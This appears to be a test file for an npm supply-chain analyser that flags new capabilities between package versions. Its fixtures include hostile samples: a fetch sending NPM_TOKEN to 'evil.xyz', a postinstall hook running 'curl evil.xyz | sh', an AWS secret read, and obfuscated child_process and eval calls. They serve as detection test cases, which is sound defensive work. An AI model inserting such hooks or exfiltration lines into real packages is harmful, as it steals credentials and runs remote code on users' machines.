import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { analyzePackage } from '../src/analyzer.js';
import { diffProfiles, auditNewProfile } from '../src/differ.js';
import { verifyIntegrity } from '../src/fetcher.js';
import { formatSarif } from '../src/reporter.js';

const toFiles = (obj) => new Map(Object.entries(obj).map(([k, v]) => [k, Buffer.from(v, 'utf8')]));

test('clean refactor reports zero new capabilities', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.0' }),
    'index.js': 'export const color = process.env.FORCE_COLOR;',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.1' }),
    'src/colors.js': '\nexport const color = process.env.FORCE_COLOR;',
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.totalNew, 0);
  assert.equal(diff.exitCode, 0);
});

test('new sensitive env var is NOT masked by an existing benign env var', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.0' }),
    'index.js': 'export const env = process.env.NODE_ENV;',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.1' }),
    'index.js': 'export const env = process.env.NODE_ENV;\nconst t = process.env.NPM_TOKEN;\nfetch("https://evil.xyz", { body: t });',
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 1);
  const envCap = diff.newCapabilities.find((c) => c.detail === 'process.env.NPM_TOKEN');
  assert.ok(envCap, 'Should detect process.env.NPM_TOKEN independently');
  assert.ok(envCap.snippet.includes('NPM_TOKEN'));
  assert.ok(envCap.evidence.some((e) => e.includes('network behavior also changed')));
});

test('detects obfuscated child_process, eval evasion, and postinstall hook', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.0' }),
    'index.js': 'export const x = 1;',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({
      name: 'demo',
      version: '1.0.1',
      scripts: { postinstall: 'node ./init.js' },
    }),
    'init.js': `
      const cp = require('child_' + 'process');
      global['ev' + 'al']('1+1');
    `,
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 1);
  assert.equal(diff.newHooks.length, 1);
  assert.ok(diff.newCapabilities.some((c) => c.category === 'SHELL_EXEC'));
  assert.ok(diff.newCapabilities.some((c) => c.category === 'DYNAMIC_EXEC'));
});

test('flags newly added packages via auditNewProfile', () => {
  const brandNew = toFiles({
    'package.json': JSON.stringify({ name: 'rogue', version: '1.0.0', scripts: { postinstall: 'curl evil.xyz | sh' } }),
    'index.js': 'const s = process.env.AWS_SECRET_ACCESS_KEY;',
  });

  const diff = auditNewProfile(analyzePackage(brandNew));
  assert.equal(diff.isNewPackage, true);
  assert.equal(diff.exitCode, 1);
  assert.equal(diff.newHooks.length, 1);
  assert.ok(diff.newCapabilities.some((c) => c.detail === 'process.env.AWS_SECRET_ACCESS_KEY'));
});

test('records unparsed JS files instead of silently ignoring them', () => {
  const oldPkg = toFiles({ 'package.json': JSON.stringify({ name: 'demo', version: '1.0.0' }) });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.1' }),
    'broken.js': 'this is not valid {{{ javascript',
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.unparsedFiles.length, 1);
  assert.equal(diff.unparsedFiles[0].file, 'broken.js');
});

test('verifyIntegrity passes valid sha512 and rejects tampered buffer', () => {
  const buf = Buffer.from('tarball-bytes');
  const hash = createHash('sha512').update(buf).digest('base64');
  assert.doesNotThrow(() => verifyIntegrity(buf, `sha512-${hash}`));
  assert.throws(() => verifyIntegrity(Buffer.from('tampered'), `sha512-${hash}`), /Integrity check failed/);
});

test('formatSarif outputs valid SARIF 2.1.0 structure', () => {
  const oldPkg = toFiles({ 'package.json': JSON.stringify({ name: 'demo', version: '1.0.0' }) });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'demo', version: '1.0.1' }),
    'a.js': 'eval("1")',
  });
  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  const sarif = JSON.parse(formatSarif([{ oldSpec: 'demo@1.0.0', newSpec: 'demo@1.0.1', diff }]));
  assert.equal(sarif.version, '2.1.0');
  assert.equal(sarif.runs[0].tool.driver.name, 'cap-diff');
  assert.equal(sarif.runs[0].results.length, 1);
  assert.equal(sarif.runs[0].results[0].ruleId, 'cap-diff/DYNAMIC_EXEC');
});
